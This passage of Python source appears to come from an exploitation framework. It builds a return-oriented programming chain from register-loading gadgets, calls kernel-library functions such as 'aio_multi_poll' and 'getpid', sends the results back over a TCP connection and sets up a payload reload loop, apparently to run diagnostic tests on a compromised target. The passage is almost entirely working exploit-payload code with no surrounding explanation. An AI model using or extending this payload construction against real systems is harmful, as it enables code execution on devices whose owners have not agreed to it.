            r.sleep(200000)
            r.align()
            r.pop_rdi(S + 0x400); r.pop_rdx(S + 0x410)
            r.pop_rsi(n)
            r.call_lk('aio_multi_poll')
            r.pop_rdi(S + 0x410)
            r.qw(r._lc(r.fw.lc['load_rdi']))
            r.pop_rdi(result_buf); r.store()
            r.pop_rdi(S + 0x400)
            r.qw(r._lc(r.fw.lc['load_rdi']))
            r.pop_rdi(result_buf + 4); r.store()
        elif test_name == 'getpid':
            r.call_lk('getpid')
            r.pop_rdi(result_buf + 4); r.store()
            r.pop_rax(0)
            r.pop_rdi(result_buf); r.store()
        buf_slot = r.tcp_send(8)
        r.set(buf_slot, result_buf)
        r.sleep(100000)
        r.reload_loop(self._reload_dest(), size=self.RELOAD_SIZE, conn_fd_loc=self.CONN_FD_LOC)
        diag_msg_off = r.place(f'DIAG:{test_name}\x00'.encode())
        r.set(diag_msg_slot, r.addr(diag_msg_off))
        return r.build(auto_ending=False)
